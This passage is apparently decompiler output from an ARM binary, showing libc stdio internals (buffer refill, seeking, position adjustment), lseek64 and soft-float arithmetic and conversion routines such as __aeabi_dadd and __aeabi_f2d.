      }
    }
  }
  else {
    uVar2 = 0;
  }
  return uVar2;
}

// ---- __stdio_adjust_position @ 00023e14 ----

uint __stdio_adjust_position(ushort *param_1,uint *param_2)

{
  ushort uVar1;
  uint uVar2;
  uint uVar3;
  int iVar4;
  uint uVar5;
  uint uVar6;
  int extraout_r3;
  bool bVar7;
  
  uVar1 = *param_1;
  uVar3 = uVar1 & 3;
  if ((((uVar1 & 3) != 0) && (uVar3 = uVar3 - 1, uVar3 != 0)) && ((uVar1 & 0x800) != 0)) {
    if ((uVar3 == 2) || (*(int *)(param_1 + 0x14) != 0)) {
      return 0xffffffff;
    }
    uVar5 = *(uint *)(param_1 + 0x16);
    bVar7 = uVar5 != 0;
    if (bVar7) {
      uVar5 = (uint)(byte)param_1[1];
    }
    uVar3 = -(uint)*(byte *)((int)param_1 + 3);
    if (bVar7) {
      uVar3 = uVar3 - uVar5;
    }
  }
  if ((uVar1 & 0x40) == 0) {
    iVar4 = *(int *)(param_1 + 10);
  }
  else {
    iVar4 = *(int *)(param_1 + 4);
  }
  uVar5 = *param_2;
  uVar2 = param_2[1];
  uVar3 = (uVar3 - *(int *)(param_1 + 8)) + iVar4;
  uVar6 = uVar2 - (((int)uVar3 >> 0x1f) + (uint)(uVar5 < uVar3));
  *param_2 = uVar5 - uVar3;
  param_2[1] = uVar6;
  if (((int)uVar2 < (int)uVar6) || ((uVar6 == uVar2 && (uVar5 < uVar5 - uVar3)))) {
    uVar3 = -uVar3;
  }
  if ((int)uVar3 < 0) {
    iVar4 = __aeabi_read_tp();
    *(undefined4 *)(iVar4 + *(int *)(extraout_r3 + 0x23ec0)) = 0x4b;
  }
  return uVar3;
}

// ---- __stdio_rfill @ 00023edc ----

void __stdio_rfill(int param_1)

{
  int iVar1;
  
  iVar1 = __stdio_READ(param_1,*(int *)(param_1 + 8),*(int *)(param_1 + 0xc) - *(int *)(param_1 + 8)
                      );
  *(int *)(param_1 + 0x14) = *(int *)(param_1 + 8) + iVar1;
  *(int *)(param_1 + 0x10) = *(int *)(param_1 + 8);
  return;
}

// ---- __stdio_trans2r_o @ 00023f0c ----

uint __stdio_trans2r_o(ushort *param_1,ushort param_2)

{
  ushort uVar1;
  int iVar2;
  int extraout_r3;
  
  uVar1 = *param_1;
  if ((param_2 & uVar1) == 0) {
    if ((uVar1 & 0x880) == 0) {
      *param_1 = param_2 | uVar1;
      goto LAB_00023f34;
    }
  }
  else {
LAB_00023f34:
    uVar1 = *param_1;
    if ((uVar1 & 0x10) == 0) {
      if ((uVar1 & 0x40) == 0) {
LAB_00023f90:
        *param_1 = *param_1 | 1;
        return uVar1 & 0x10;
      }
      iVar2 = __stdio_wcommit();
      if (iVar2 == 0) {
        *(undefined4 *)(param_1 + 0xe) = *(undefined4 *)(param_1 + 4);
        *param_1 = *param_1 & 0xffbf;
        goto LAB_00023f90;
      }
      goto LAB_00023f54;
    }
  }
  iVar2 = __aeabi_read_tp();
  *(undefined4 *)(iVar2 + *(int *)(extraout_r3 + 0x23f50)) = 9;
LAB_00023f54:
  *param_1 = *param_1 | 8;
  return 0xffffffff;
}

// ---- __stdio_seek @ 00023fb0 ----

undefined4 __stdio_seek(int param_1,__off64_t *param_2,int param_3)

{
  undefined4 uVar1;
  __off64_t _Var2;
  
  _Var2 = lseek64(*(int *)(param_1 + 4),*param_2,param_3);
  uVar1 = (undefined4)_Var2;
  if (-1 < _Var2) {
    *param_2 = _Var2;
    uVar1 = 0;
  }
  return uVar1;
}

// ---- __sigjmp_save @ 00023fec ----

undefined4 __sigjmp_save(int param_1,int param_2)

{
  int iVar1;
  undefined4 uVar2;
  
  if ((param_2 == 0) ||
     (iVar1 = sigprocmask(0,(sigset_t *)0x0,(sigset_t *)(param_1 + 0x104)), iVar1 != 0)) {
    uVar2 = 0;
  }
  else {
    uVar2 = 1;
  }
  *(undefined4 *)(param_1 + 0x100) = uVar2;
  return 0;
}

// ---- lseek64 @ 0002402c ----

__off64_t lseek64(int __fd,__off64_t __offset,int __whence)

{
  int iVar1;
  int extraout_r2;
  int extraout_r3;
  undefined4 local_18;
  undefined4 uStack_14;
  
  software_interrupt(0);
  if ((uint)__fd < 0xfffff001) {
    iVar1 = __fd;
    if (__fd == 0) goto LAB_0002408c;
  }
  else {
    iVar1 = __aeabi_read_tp(__fd,(int)((ulonglong)__offset >> 0x20),__fd,DAT_00024098);
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x24068)) = -extraout_r2;
    iVar1 = -1;
  }
  local_18 = iVar1;
  uStack_14 = local_18 >> 0x1f;
LAB_0002408c:
  return CONCAT44(uStack_14,local_18);
}

// ---- __aeabi_drsub @ 0002409c ----

void __aeabi_drsub(undefined4 param_1,uint param_2)

{
  __aeabi_dadd(param_1,param_2 ^ 0x80000000);
  return;
}

// ---- __subdf3 @ 000240a4 ----

ulonglong __subdf3(uint param_1,uint param_2,uint param_3,uint param_4)

{
  int iVar1;
  uint uVar2;
  byte bVar3;
  byte bVar4;
  uint uVar5;
  uint uVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  int iVar10;
  uint uVar11;
  uint uVar12;
  uint uVar13;
  bool bVar14;
  bool bVar15;
  bool bVar16;
  
  uVar8 = param_4 ^ 0x80000000;
  uVar11 = param_2 << 1;
  param_4 = param_4 << 1;
  iVar10 = (int)uVar11 >> 0x15;
  iVar1 = (int)param_4 >> 0x15;
  if ((((uVar11 == param_4 && param_1 == param_3 || uVar11 == 0 && param_1 == 0) ||
       param_4 == 0 && param_3 == 0) || iVar10 == -1) || iVar1 == -1) {
    if (iVar10 == -1 || iVar1 == -1) {
      uVar11 = uVar8;
      uVar12 = param_3;
      if (iVar10 == -1) {
        uVar11 = param_2;
        uVar12 = param_1;
      }
      if (iVar10 != -1 || iVar1 != -1) {
        param_3 = uVar12;
        uVar8 = uVar11;
      }
      bVar14 = (uVar11 & 0xfffff) == 0;
      bVar15 = uVar12 == 0 && bVar14;
      if (uVar12 == 0 && bVar14) {
        bVar15 = param_3 == 0 && (uVar8 & 0xfffff) == 0;
      }
      if (bVar15) {
        bVar15 = uVar11 == uVar8;
      }
      if (!bVar15) {
        uVar11 = uVar11 | 0x80000;
      }
      return CONCAT44(uVar11,uVar12);
    }
    if (uVar11 != param_4 || param_1 != param_3) {
      if (uVar11 == 0 && param_1 == 0) {
        param_1 = param_3;
        param_2 = uVar8;
      }
      return CONCAT44(param_2,param_1);
    }
    if (param_2 != uVar8) {
      return 0;
    }
    if (uVar11 >> 0x15 == 0) {
      bVar3 = (byte)(param_1 >> 0x1f);
      uVar11 = param_2 * 2 + (uint)bVar3;
      if (CARRY4(param_2,param_2) || CARRY4(param_2 * 2,(uint)bVar3)) {
        uVar11 = uVar11 | 0x80000000;
      }
      return CONCAT44(uVar11,param_1 << 1);
    }
    if (uVar11 < 0xffc00000) {
      return CONCAT44(param_2 + 0x100000,param_1);
    }
    param_2 = param_2 & 0x80000000;
LAB_00024374:
    return (ulonglong)(param_2 | 0x7ff00000) << 0x20;
  }
  uVar11 = uVar11 >> 0x15;
  param_4 = param_4 >> 0x15;
  uVar12 = param_4 - uVar11;
  bVar14 = uVar12 != 0;
  if (param_4 < uVar11) {
    uVar12 = -uVar12;
  }
  uVar7 = param_1;
  uVar9 = param_2;
  if (bVar14 && uVar11 <= param_4) {
    uVar11 = uVar11 + uVar12;
    uVar7 = param_3;
    uVar9 = uVar8;
    param_3 = param_1;
    uVar8 = param_2;
  }
  if (0x36 < uVar12) {
    return CONCAT44(uVar9,uVar7);
  }
  uVar6 = uVar9 & 0xfffff | 0x100000;
  if ((uVar9 & 0x80000000) != 0) {
    bVar14 = uVar7 != 0;
    uVar7 = -uVar7;
    uVar6 = -(uVar6 + bVar14);
  }
  uVar9 = uVar8 & 0xfffff | 0x100000;
  if ((uVar8 & 0x80000000) != 0) {
    bVar14 = param_3 != 0;
    param_3 = -param_3;
    uVar9 = -(uVar9 + bVar14);
  }
  if (uVar11 == uVar12) {
    uVar9 = uVar9 ^ 0x100000;
    if (uVar11 == 0) {
      uVar6 = uVar6 ^ 0x100000;
      uVar11 = 1;
    }
    else {
      uVar12 = uVar12 - 1;
    }
  }
  uVar8 = -uVar12 + 0x20;
  if ((int)uVar12 < 0x21) {
    uVar13 = param_3 << (uVar8 & 0xff);
    param_3 = param_3 >> (uVar12 & 0xff);
    uVar5 = uVar7 + param_3;
    uVar2 = uVar9 << (uVar8 & 0xff);
    uVar8 = uVar5 + uVar2;
    uVar12 = uVar6 + CARRY4(uVar7,param_3) + ((int)uVar9 >> (uVar12 & 0xff)) +
             (uint)CARRY4(uVar5,uVar2);
  }
  else {
    uVar13 = uVar9 << (-uVar12 + 0x40 & 0xff);
    if (param_3 != 0) {
      uVar13 = uVar13 | 2;
    }
    uVar12 = (int)uVar9 >> (uVar12 - 0x20 & 0xff);
    uVar8 = uVar7 + uVar12;
    uVar12 = uVar6 + ((int)uVar9 >> 0x1f) + (uint)CARRY4(uVar7,uVar12);
  }
  param_2 = uVar12 & 0x80000000;
  uVar7 = uVar12;
  if ((int)uVar12 < 0) {
    bVar14 = uVar13 == 0;
    uVar13 = -uVar13;
    uVar7 = -uVar8;
    uVar8 = -(uVar8 + !bVar14);
    uVar7 = -(uVar12 + (bVar14 <= uVar7));
  }
  if (0xfffff < uVar7) {
    uVar9 = uVar11 - 1;
    if (0x1fffff < uVar7) {
      bVar3 = (byte)uVar7;
      uVar7 = uVar7 >> 1;
      bVar4 = (byte)uVar8;
      uVar8 = (uint)(bVar3 & 1) << 0x1f | uVar8 >> 1;
      uVar13 = (uint)(bVar4 & 1) << 0x1f | uVar13 >> 1;
      uVar9 = uVar11;
      if (0xffbfffff < uVar11 * 0x200000) goto LAB_00024374;
    }
LAB_000241c4:
    bVar14 = 0x7fffffff < uVar13;
    if (uVar13 == 0x80000000) {
      bVar14 = (bool)((byte)uVar8 & 1);
    }
    return CONCAT44(uVar7 + uVar9 * 0x100000 + (uint)CARRY4(uVar8,(uint)bVar14) | param_2,
                    uVar8 + bVar14);
  }
  bVar3 = (byte)(uVar13 >> 0x1f);
  uVar13 = uVar13 << 1;
  uVar9 = uVar8 * 2;
  bVar14 = CARRY4(uVar8,uVar8);
  uVar8 = uVar8 * 2 + (uint)bVar3;
  uVar7 = uVar7 * 2 + (uint)(bVar14 || CARRY4(uVar9,(uint)bVar3));
  uVar9 = uVar11 - 2;
  if ((uVar7 & 0x100000) != 0) goto LAB_000241c4;
  if (uVar7 == 0) {
    iVar10 = 0x34;
    uVar11 = 0;
  }
  else {
    iVar10 = 0x14;
    uVar11 = uVar8;
    uVar8 = uVar7;
  }
  uVar7 = uVar8;
  if (0xffff < uVar8) {
    uVar7 = uVar8 >> 0x10;
    iVar10 = iVar10 + -0x10;
  }
  if (0xff < uVar7) {
    uVar7 = uVar7 >> 8;
    iVar10 = iVar10 + -8;
  }
  if (0xf < uVar7) {
    uVar7 = uVar7 >> 4;
    iVar10 = iVar10 + -4;
  }
  if (uVar7 < 4) {
    iVar10 = iVar10 - (uVar7 >> 1);
  }
  else {
    iVar10 = iVar10 + -2;
  }
  uVar6 = iVar10 - (uVar7 >> 3);
  bVar16 = SBORROW4(uVar6,0x20);
  uVar7 = uVar6 - 0x20;
  bVar14 = (int)uVar7 < 0;
  bVar15 = uVar7 == 0;
  if ((int)uVar6 < 0x20) {
    bVar16 = SCARRY4(uVar7,0xc);
    iVar10 = uVar6 - 0x14;
    bVar14 = iVar10 < 0;
    bVar15 = iVar10 == 0;
    uVar7 = uVar6;
    if (!bVar15 && bVar14 == bVar16) {
      uVar11 = uVar8 << (uVar6 & 0xff);
      uVar8 = uVar8 >> (0xcU - iVar10 & 0xff);
      goto LAB_0002427c;
    }
  }
  if (bVar15 || bVar14 != bVar16) {
    uVar13 = 0x20 - uVar7;
  }
  uVar8 = uVar8 << (uVar7 & 0xff);
  if (bVar15 || bVar14 != bVar16) {
    uVar8 = uVar8 | uVar11 >> (uVar13 & 0xff);
    uVar11 = uVar11 << (uVar7 & 0xff);
  }
LAB_0002427c:
  if ((int)uVar6 <= (int)uVar9) {
    return CONCAT44(uVar8 + (uVar9 - uVar6) * 0x100000 | param_2,uVar11);
  }
  uVar7 = ~(uVar9 - uVar6);
  if ((int)uVar7 < 0x1f) {
    iVar10 = uVar7 - 0x13;
    if (iVar10 != 0 && iVar10 < 0 == SCARRY4(uVar7 - 0x1f,0xc)) {
      return CONCAT44(uVar12,uVar11 >> (0x20 - (0xcU - iVar10) & 0xff) |
                             uVar8 << (0xcU - iVar10 & 0xff)) & 0x80000000ffffffff;
    }
    uVar7 = uVar7 + 1;
    return CONCAT44(param_2 | uVar8 >> (uVar7 & 0xff),
                    uVar11 >> (uVar7 & 0xff) | uVar8 << (0x20 - uVar7 & 0xff));
  }
  return CONCAT44(uVar12,uVar8 >> (uVar7 - 0x1f & 0xff)) & 0x80000000ffffffff;
}

// ---- __aeabi_dadd @ 000240a8 ----

ulonglong __aeabi_dadd(uint param_1,uint param_2,uint param_3,uint param_4)

{
  int iVar1;
  uint uVar2;
  byte bVar3;
  byte bVar4;
  uint uVar5;
  uint uVar6;
  uint uVar7;
  int iVar8;
  uint uVar9;
  uint uVar10;
  uint uVar11;
  uint uVar12;
  uint uVar13;
  bool bVar14;
  bool bVar15;
  bool bVar16;
  
  uVar9 = param_2 << 1;
  uVar6 = param_4 << 1;
  iVar8 = (int)uVar9 >> 0x15;
  iVar1 = (int)uVar6 >> 0x15;
  if ((((uVar9 == uVar6 && param_1 == param_3 || uVar9 == 0 && param_1 == 0) ||
       uVar6 == 0 && param_3 == 0) || iVar8 == -1) || iVar1 == -1) {
    if (iVar8 == -1 || iVar1 == -1) {
      uVar9 = param_4;
      uVar6 = param_3;
      if (iVar8 == -1) {
        uVar9 = param_2;
        uVar6 = param_1;
      }
      if (iVar8 != -1 || iVar1 != -1) {
        param_3 = uVar6;
        param_4 = uVar9;
      }
      bVar14 = (uVar9 & 0xfffff) == 0;
      bVar15 = uVar6 == 0 && bVar14;
      if (uVar6 == 0 && bVar14) {
        bVar15 = param_3 == 0 && (param_4 & 0xfffff) == 0;
      }
      if (bVar15) {
        bVar15 = uVar9 == param_4;
      }
      if (!bVar15) {
        uVar9 = uVar9 | 0x80000;
      }
      return CONCAT44(uVar9,uVar6);
    }
    if (uVar9 != uVar6 || param_1 != param_3) {
      if (uVar9 == 0 && param_1 == 0) {
        param_1 = param_3;
        param_2 = param_4;
      }
      return CONCAT44(param_2,param_1);
    }
    if (param_2 != param_4) {
      return 0;
    }
    if (uVar9 >> 0x15 == 0) {
      bVar3 = (byte)(param_1 >> 0x1f);
      uVar9 = param_2 * 2 + (uint)bVar3;
      if (CARRY4(param_2,param_2) || CARRY4(param_2 * 2,(uint)bVar3)) {
        uVar9 = uVar9 | 0x80000000;
      }
      return CONCAT44(uVar9,param_1 << 1);
    }
    if (uVar9 < 0xffc00000) {
      return CONCAT44(param_2 + 0x100000,param_1);
    }
    param_2 = param_2 & 0x80000000;
LAB_00024374:
    return (ulonglong)(param_2 | 0x7ff00000) << 0x20;
  }
  uVar9 = uVar9 >> 0x15;
  uVar6 = uVar6 >> 0x15;
  uVar11 = uVar6 - uVar9;
  bVar14 = uVar11 != 0;
  if (uVar6 < uVar9) {
    uVar11 = -uVar11;
  }
  uVar10 = param_1;
  uVar7 = param_2;
  if (bVar14 && uVar9 <= uVar6) {
    uVar9 = uVar9 + uVar11;
    uVar10 = param_3;
    uVar7 = param_4;
    param_3 = param_1;
    param_4 = param_2;
  }
  if (0x36 < uVar11) {
    return CONCAT44(uVar7,uVar10);
  }
  uVar6 = uVar7 & 0xfffff | 0x100000;
  if ((uVar7 & 0x80000000) != 0) {
    bVar14 = uVar10 != 0;
    uVar10 = -uVar10;
    uVar6 = -(uVar6 + bVar14);
  }
  uVar7 = param_4 & 0xfffff | 0x100000;
  if ((param_4 & 0x80000000) != 0) {
    bVar14 = param_3 != 0;
    param_3 = -param_3;
    uVar7 = -(uVar7 + bVar14);
  }
  if (uVar9 == uVar11) {
    uVar7 = uVar7 ^ 0x100000;
    if (uVar9 == 0) {
      uVar6 = uVar6 ^ 0x100000;
      uVar9 = 1;
    }
    else {
      uVar11 = uVar11 - 1;
    }
  }
  uVar13 = -uVar11 + 0x20;
  if ((int)uVar11 < 0x21) {
    uVar12 = param_3 << (uVar13 & 0xff);
    param_3 = param_3 >> (uVar11 & 0xff);
    uVar5 = uVar10 + param_3;
    uVar2 = uVar7 << (uVar13 & 0xff);
    uVar13 = uVar5 + uVar2;
    uVar6 = uVar6 + CARRY4(uVar10,param_3) + ((int)uVar7 >> (uVar11 & 0xff)) +
            (uint)CARRY4(uVar5,uVar2);
  }
  else {
    uVar12 = uVar7 << (-uVar11 + 0x40 & 0xff);
    if (param_3 != 0) {
      uVar12 = uVar12 | 2;
    }
    uVar11 = (int)uVar7 >> (uVar11 - 0x20 & 0xff);
    uVar13 = uVar10 + uVar11;
    uVar6 = uVar6 + ((int)uVar7 >> 0x1f) + (uint)CARRY4(uVar10,uVar11);
  }
  param_2 = uVar6 & 0x80000000;
  uVar11 = uVar6;
  if ((int)uVar6 < 0) {
    bVar14 = uVar12 == 0;
    uVar12 = -uVar12;
    uVar11 = -uVar13;
    uVar13 = -(uVar13 + !bVar14);
    uVar11 = -(uVar6 + (bVar14 <= uVar11));
  }
  if (0xfffff < uVar11) {
    uVar10 = uVar9 - 1;
    if (0x1fffff < uVar11) {
      bVar3 = (byte)uVar11;
      uVar11 = uVar11 >> 1;
      bVar4 = (byte)uVar13;
      uVar13 = (uint)(bVar3 & 1) << 0x1f | uVar13 >> 1;
      uVar12 = (uint)(bVar4 & 1) << 0x1f | uVar12 >> 1;
      uVar10 = uVar9;
      if (0xffbfffff < uVar9 * 0x200000) goto LAB_00024374;
    }
LAB_000241c4:
    bVar14 = 0x7fffffff < uVar12;
    if (uVar12 == 0x80000000) {
      bVar14 = (bool)((byte)uVar13 & 1);
    }
    return CONCAT44(uVar11 + uVar10 * 0x100000 + (uint)CARRY4(uVar13,(uint)bVar14) | param_2,
                    uVar13 + bVar14);
  }
  bVar3 = (byte)(uVar12 >> 0x1f);
  uVar12 = uVar12 << 1;
  uVar10 = uVar13 * 2;
  bVar14 = CARRY4(uVar13,uVar13);
  uVar13 = uVar13 * 2 + (uint)bVar3;
  uVar11 = uVar11 * 2 + (uint)(bVar14 || CARRY4(uVar10,(uint)bVar3));
  uVar10 = uVar9 - 2;
  if ((uVar11 & 0x100000) != 0) goto LAB_000241c4;
  if (uVar11 == 0) {
    iVar8 = 0x34;
    uVar9 = 0;
  }
  else {
    iVar8 = 0x14;
    uVar9 = uVar13;
    uVar13 = uVar11;
  }
  uVar11 = uVar13;
  if (0xffff < uVar13) {
    uVar11 = uVar13 >> 0x10;
    iVar8 = iVar8 + -0x10;
  }
  if (0xff < uVar11) {
    uVar11 = uVar11 >> 8;
    iVar8 = iVar8 + -8;
  }
  if (0xf < uVar11) {
    uVar11 = uVar11 >> 4;
    iVar8 = iVar8 + -4;
  }
  if (uVar11 < 4) {
    iVar8 = iVar8 - (uVar11 >> 1);
  }
  else {
    iVar8 = iVar8 + -2;
  }
  uVar7 = iVar8 - (uVar11 >> 3);
  bVar16 = SBORROW4(uVar7,0x20);
  uVar11 = uVar7 - 0x20;
  bVar14 = (int)uVar11 < 0;
  bVar15 = uVar11 == 0;
  if ((int)uVar7 < 0x20) {
    bVar16 = SCARRY4(uVar11,0xc);
    iVar8 = uVar7 - 0x14;
    bVar14 = iVar8 < 0;
    bVar15 = iVar8 == 0;
    uVar11 = uVar7;
    if (!bVar15 && bVar14 == bVar16) {
      uVar9 = uVar13 << (uVar7 & 0xff);
      uVar13 = uVar13 >> (0xcU - iVar8 & 0xff);
      goto LAB_0002427c;
    }
  }
  if (bVar15 || bVar14 != bVar16) {
    uVar12 = 0x20 - uVar11;
  }
  uVar13 = uVar13 << (uVar11 & 0xff);
  if (bVar15 || bVar14 != bVar16) {
    uVar13 = uVar13 | uVar9 >> (uVar12 & 0xff);
    uVar9 = uVar9 << (uVar11 & 0xff);
  }
LAB_0002427c:
  if ((int)uVar7 <= (int)uVar10) {
    return CONCAT44(uVar13 + (uVar10 - uVar7) * 0x100000 | param_2,uVar9);
  }
  uVar11 = ~(uVar10 - uVar7);
  if ((int)uVar11 < 0x1f) {
    iVar8 = uVar11 - 0x13;
    if (iVar8 != 0 && iVar8 < 0 == SCARRY4(uVar11 - 0x1f,0xc)) {
      return CONCAT44(uVar6,uVar9 >> (0x20 - (0xcU - iVar8) & 0xff) |
                            uVar13 << (0xcU - iVar8 & 0xff)) & 0x80000000ffffffff;
    }
    uVar11 = uVar11 + 1;
    return CONCAT44(param_2 | uVar13 >> (uVar11 & 0xff),
                    uVar9 >> (uVar11 & 0xff) | uVar13 << (0x20 - uVar11 & 0xff));
  }
  return CONCAT44(uVar6,uVar13 >> (uVar11 - 0x1f & 0xff)) & 0x80000000ffffffff;
}

// ---- __floatunsidf @ 000243b8 ----
ulonglong __floatunsidf(uint param_1)

{
  uint uVar1;
  uint uVar2;
  int iVar3;
  uint uVar4;
  uint in_r12;
  bool bVar5;
  bool bVar6;
  bool bVar7;
  
  if (param_1 == 0) {
    return 0;
  }
  iVar3 = 0x34;
  uVar1 = 0;
  uVar2 = param_1;
  if (0xffff < param_1) {
    uVar2 = param_1 >> 0x10;
    iVar3 = 0x24;
  }
  if (0xff < uVar2) {
    uVar2 = uVar2 >> 8;
    iVar3 = iVar3 + -8;
  }
  if (0xf < uVar2) {
    uVar2 = uVar2 >> 4;
    iVar3 = iVar3 + -4;
  }
  if (uVar2 < 4) {
    iVar3 = iVar3 - (uVar2 >> 1);
  }
  else {
    iVar3 = iVar3 + -2;
  }
  uVar4 = iVar3 - (uVar2 >> 3);
  bVar7 = SBORROW4(uVar4,0x20);
  uVar2 = uVar4 - 0x20;
  bVar5 = (int)uVar2 < 0;
  bVar6 = uVar2 == 0;
  if ((int)uVar4 < 0x20) {
    bVar7 = SCARRY4(uVar2,0xc);
    iVar3 = uVar4 - 0x14;
    bVar5 = iVar3 < 0;
    bVar6 = iVar3 == 0;
    uVar2 = uVar4;
    if (!bVar6 && bVar5 == bVar7) {
      uVar1 = param_1 << (uVar4 & 0xff);
      param_1 = param_1 >> (0xcU - iVar3 & 0xff);
      goto LAB_0002427c;
    }
  }
  if (bVar6 || bVar5 != bVar7) {
    in_r12 = 0x20 - uVar2;
  }
  param_1 = param_1 << (uVar2 & 0xff);
  if (bVar6 || bVar5 != bVar7) {
    param_1 = param_1 | 0U >> (in_r12 & 0xff);
    uVar1 = 0 << (uVar2 & 0xff);
  }
LAB_0002427c:
  if ((int)uVar4 < 0x433) {
    return CONCAT44(param_1 + (0x432 - uVar4) * 0x100000,uVar1);
  }
  uVar2 = ~(0x432 - uVar4);
  if (0x1e < (int)uVar2) {
    return (ulonglong)(param_1 >> (uVar2 - 0x1f & 0xff));
  }
  iVar3 = uVar2 - 0x13;
  if (iVar3 == 0 || iVar3 < 0 != SCARRY4(uVar2 - 0x1f,0xc)) {
    uVar2 = uVar2 + 1;
    return CONCAT44(param_1 >> (uVar2 & 0xff),
                    uVar1 >> (uVar2 & 0xff) | param_1 << (0x20 - uVar2 & 0xff));
  }
  return (ulonglong)(uVar1 >> (0x20 - (0xcU - iVar3) & 0xff) | param_1 << (0xcU - iVar3 & 0xff));
}

// ---- __aeabi_i2d @ 000243dc ----
ulonglong __aeabi_i2d(uint param_1)

{
  uint uVar1;
  uint uVar2;
  uint uVar3;
  int iVar4;
  uint uVar5;
  uint uVar6;
  uint in_r12;
  bool bVar7;
  bool bVar8;
  bool bVar9;
  
  if (param_1 == 0) {
    return 0;
  }
  uVar6 = param_1 & 0x80000000;
  uVar2 = param_1;
  if ((int)uVar6 < 0) {
    uVar2 = -param_1;
  }
  iVar4 = 0x34;
  uVar1 = 0;
  uVar3 = uVar2;
  if (0xffff < uVar2) {
    uVar3 = uVar2 >> 0x10;
    iVar4 = 0x24;
  }
  if (0xff < uVar3) {
    uVar3 = uVar3 >> 8;
    iVar4 = iVar4 + -8;
  }
  if (0xf < uVar3) {
    uVar3 = uVar3 >> 4;
    iVar4 = iVar4 + -4;
  }
  if (uVar3 < 4) {
    iVar4 = iVar4 - (uVar3 >> 1);
  }
  else {
    iVar4 = iVar4 + -2;
  }
  uVar5 = iVar4 - (uVar3 >> 3);
  bVar9 = SBORROW4(uVar5,0x20);
  uVar3 = uVar5 - 0x20;
  bVar7 = (int)uVar3 < 0;
  bVar8 = uVar3 == 0;
  if ((int)uVar5 < 0x20) {
    bVar9 = SCARRY4(uVar3,0xc);
    iVar4 = uVar5 - 0x14;
    bVar7 = iVar4 < 0;
    bVar8 = iVar4 == 0;
    uVar3 = uVar5;
    if (!bVar8 && bVar7 == bVar9) {
      uVar1 = uVar2 << (uVar5 & 0xff);
      uVar2 = uVar2 >> (0xcU - iVar4 & 0xff);
      goto LAB_0002427c;
    }
  }
  if (bVar8 || bVar7 != bVar9) {
    in_r12 = 0x20 - uVar3;
  }
  uVar2 = uVar2 << (uVar3 & 0xff);
  if (bVar8 || bVar7 != bVar9) {
    uVar2 = uVar2 | 0U >> (in_r12 & 0xff);
    uVar1 = 0 << (uVar3 & 0xff);
  }
LAB_0002427c:
  if ((int)uVar5 < 0x433) {
    return CONCAT44(uVar2 + (0x432 - uVar5) * 0x100000 | uVar6,uVar1);
  }
  uVar3 = ~(0x432 - uVar5);
  if (0x1e < (int)uVar3) {
    return CONCAT44(param_1,uVar2 >> (uVar3 - 0x1f & 0xff)) & 0x80000000ffffffff;
  }
  iVar4 = uVar3 - 0x13;
  if (iVar4 == 0 || iVar4 < 0 != SCARRY4(uVar3 - 0x1f,0xc)) {
    uVar3 = uVar3 + 1;
    return CONCAT44(uVar6 | uVar2 >> (uVar3 & 0xff),
                    uVar1 >> (uVar3 & 0xff) | uVar2 << (0x20 - uVar3 & 0xff));
  }
  return CONCAT44(param_1,uVar1 >> (0x20 - (0xcU - iVar4) & 0xff) | uVar2 << (0xcU - iVar4 & 0xff))
         & 0x80000000ffffffff;
}

// ---- __aeabi_f2d @ 00024404 ----

ulonglong __aeabi_f2d(uint param_1,undefined4 param_2,undefined4 param_3,uint param_4)

{
  uint uVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  int iVar5;
  uint uVar6;
  uint in_r12;
  bool bVar7;
  bool bVar8;
  bool bVar9;
  
  uVar3 = param_1 << 1;
  bVar8 = uVar3 == 0;
  uVar1 = param_1 & 0x80000000;
  uVar4 = (uint)((int)uVar3 >> 3) >> 1;
  uVar2 = uVar1 | uVar4;
  param_1 = param_1 << 0x1d;
  if (!bVar8) {
    param_4 = uVar3 & 0xff000000;
    bVar8 = param_4 == 0;
  }
  if (!bVar8) {
    bVar8 = param_4 == 0xff000000;
  }
  if (!bVar8) {
    return CONCAT44(uVar2,param_1) ^ 0x3800000000000000;
  }
  if (uVar3 == 0 || param_4 == 0xff000000) {
    return CONCAT44(uVar2,param_1);
  }
  if (uVar4 == 0) {
    iVar5 = 0x34;
    uVar3 = 0;
  }
  else {
    iVar5 = 0x14;
    uVar3 = param_1;
    param_1 = uVar4;
  }
  uVar4 = param_1;
  if (0xffff < param_1) {
    uVar4 = param_1 >> 0x10;
    iVar5 = iVar5 + -0x10;
  }
  if (0xff < uVar4) {
    uVar4 = uVar4 >> 8;
    iVar5 = iVar5 + -8;
  }
  if (0xf < uVar4) {
    uVar4 = uVar4 >> 4;
    iVar5 = iVar5 + -4;
  }
  if (uVar4 < 4) {
    iVar5 = iVar5 - (uVar4 >> 1);
  }
  else {
    iVar5 = iVar5 + -2;
  }
  uVar6 = iVar5 - (uVar4 >> 3);
  bVar9 = SBORROW4(uVar6,0x20);
  uVar4 = uVar6 - 0x20;
  bVar8 = (int)uVar4 < 0;
  bVar7 = uVar4 == 0;
  if ((int)uVar6 < 0x20) {
    bVar9 = SCARRY4(uVar4,0xc);
    iVar5 = uVar6 - 0x14;
    bVar8 = iVar5 < 0;
    bVar7 = iVar5 == 0;
    uVar4 = uVar6;
    if (!bVar7 && bVar8 == bVar9) {
      uVar3 = param_1 << (uVar6 & 0xff);
      param_1 = param_1 >> (0xcU - iVar5 & 0xff);
      goto LAB_0002427c;
    }
  }
  if (bVar7 || bVar8 != bVar9) {
    in_r12 = 0x20 - uVar4;
  }
  param_1 = param_1 << (uVar4 & 0xff);
  if (bVar7 || bVar8 != bVar9) {
    param_1 = param_1 | uVar3 >> (in_r12 & 0xff);
    uVar3 = uVar3 << (uVar4 & 0xff);
  }
LAB_0002427c:
  if ((int)uVar6 < 0x381) {
    return CONCAT44(param_1 + (0x380 - uVar6) * 0x100000 | uVar1,uVar3);
  }
  uVar4 = ~(0x380 - uVar6);
  if ((int)uVar4 < 0x1f) {
    iVar5 = uVar4 - 0x13;
    if (iVar5 != 0 && iVar5 < 0 == SCARRY4(uVar4 - 0x1f,0xc)) {
      return CONCAT44(uVar2,uVar3 >> (0x20 - (0xcU - iVar5) & 0xff) |
                            param_1 << (0xcU - iVar5 & 0xff)) & 0x80000000ffffffff;
    }
    uVar4 = uVar4 + 1;
    return CONCAT44(uVar1 | param_1 >> (uVar4 & 0xff),
                    uVar3 >> (uVar4 & 0xff) | param_1 << (0x20 - uVar4 & 0xff));
  }
  return CONCAT44(uVar2,param_1 >> (uVar4 - 0x1f & 0xff)) & 0x80000000ffffffff;
}

// ---- __floatundidf @ 00024444 ----

ulonglong __floatundidf(uint param_1,uint param_2)

{
  byte bVar1;
  byte bVar2;
  uint uVar3;
  uint uVar4;
  int iVar5;
  uint uVar6;
  uint uVar7;
  int iVar8;
  bool bVar9;
  bool bVar10;
  bool bVar11;
  
